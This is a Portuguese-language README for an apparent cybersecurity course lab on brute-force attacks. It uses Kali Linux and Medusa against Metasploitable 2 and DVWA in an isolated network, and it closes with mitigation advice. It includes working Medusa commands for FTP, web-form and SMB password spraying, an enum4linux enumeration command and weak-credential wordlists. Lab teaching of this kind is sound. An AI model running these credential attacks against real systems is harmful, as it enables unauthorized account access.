Desafio de Cybersegurança — Ataques de Força Bruta com Kali Linux e Medusa
🎯 Objetivo
Este projeto tem como objetivo demonstrar, em ambiente controlado e isolado, a execução de ataques de força bruta contra serviços comuns (FTP, formulário web e SMB), utilizando o Kali Linux e a ferramenta Medusa, contra os ambientes intencionalmente vulneráveis Metasploitable 2 e DVWA.
O propósito é puramente educacional: compreender como esses ataques funcionam na prática para, a partir disso, propor medidas de mitigação e reforçar boas práticas de segurança.
> ⚠️ \\\*\\\*Aviso:\\\*\\\* todos os testes foram realizados em uma rede isolada (host-only), sem acesso à internet ou a qualquer sistema de produção. Reproduzir estas técnicas fora de ambiente controlado e autorizado é ilegal.
---
🧪 Ambiente de testes
Componente	Detalhe
Hipervisor	VirtualBox
Atacante	Kali Linux
Alvo	Metasploitable 2 (FTP, SMB) + DVWA (aplicação web)
Rede	Host-only (isolada, sem saída para internet)
Configuração da rede
Criada uma rede host-only no VirtualBox (ex: `vboxnet0`).
Ambas as VMs (Kali e Metasploitable 2) configuradas com adaptador de rede em modo Host-only Adapter, usando a mesma rede.
Conectividade validada com `ping` entre as VMs antes de iniciar os testes.
---
📝 Wordlists utilizadas
Wordlists simples, criadas propositalmente com valores fracos e comuns, apenas para fins de demonstração.
`wordlists/usernames.txt`
```
msfadmin
admin
user
root
```
`wordlists/passwords.txt`
```
msfadmin
password
123456
admin
```
---
🔨 Cenário 1 — Força bruta em FTP
Comando utilizado:
```bash
medusa -h <IP\\\_ALVO> -U wordlists/usernames.txt -P wordlists/passwords.txt -M ftp
```
Resultado:
Tentativas realizadas: (preencher)
Credencial válida encontrada: (preencher, ex: msfadmin:msfadmin)
Tempo até sucesso: (preencher)
Evidência:
![Ataque FTP](images/ftp-attack.png)
---
🔨 Cenário 2 — Automação de tentativas em formulário web (DVWA)
Nível de segurança do DVWA configurado como low para o teste.
Comando utilizado:
```bash
medusa -h <IP\\\_ALVO> -U wordlists/usernames.txt -P wordlists/passwords.txt \\\\
  -M http -m DIR:/dvwa/login.php \\\\
  -m FORM:'username=^USER^\\\&password=^PASS^\\\&Login=Login'
```
> Os nomes dos campos (`username`, `password`, `Login`) foram identificados inspecionando o HTML do formulário de login do DVWA antes da execução.
Resultado:
Tentativas realizadas: (preencher)
Credencial válida encontrada: (preencher, ex: admin:password)
Evidência:
![Ataque DVWA](images/dvwa-bruteforce.png)
---
🔨 Cenário 3 — Password spraying em SMB com enumeração de usuários
Enumeração de usuários:
```bash
enum4linux -U <IP\\\_ALVO>
```
Password spraying:
```bash
medusa -h <IP\\\_ALVO> -U wordlists/usernames.txt -p 'SenhaFraca123' -M smbnt
```
Resultado:
Usuários enumerados: (preencher)
Credencial válida encontrada (se houver): (preencher)
Evidência:
![Enumeração e spraying SMB](images/smb-enum.png)
---
🛡️ Recomendações de mitigação
Serviço	Vulnerabilidade observada	Mitigação recomendada
FTP	Login anônimo/senhas fracas aceitas sem limite de tentativas	Desabilitar login anônimo, usar SFTP, bloqueio de IP após N tentativas (ex: fail2ban)
Web (DVWA)	Formulário sem proteção contra automação	CAPTCHA, rate limiting, bloqueio temporário de conta/IP, MFA, mensagens de erro genéricas
SMB	Enumeração de usuários e senhas fracas	Desabilitar SMBv1, política de senha forte, segmentação de rede, auditoria de tentativas de login
Recomendações gerais:
Monitoramento e alertas para múltiplas tentativas de autenticação falhas.
Política de senhas fortes e rotação periódica.
Autenticação multifator (MFA) sempre que possível.
Segmentação de rede para limitar superfície de ataque.
---
📚 Aprendizados
(Espaço para suas reflexões pessoais: o que mais te chamou atenção, dificuldades encontradas, o que você levaria para um ambiente real de trabalho, etc.)
---
📁 Estrutura do repositório
```
.
├── README.md
├── wordlists/
│   ├── usernames.txt
│   └── passwords.txt
└── images/
    ├── ftp-attack.png
    ├── dvwa-bruteforce.png
    └── smb-enum.png
```
---
⚖️ Disclaimer
Projeto realizado exclusivamente para fins educacionais, como parte de um curso de cybersegurança, em ambiente de laboratório isolado (host-only), sem conexão com a internet ou qualquer rede de produção.
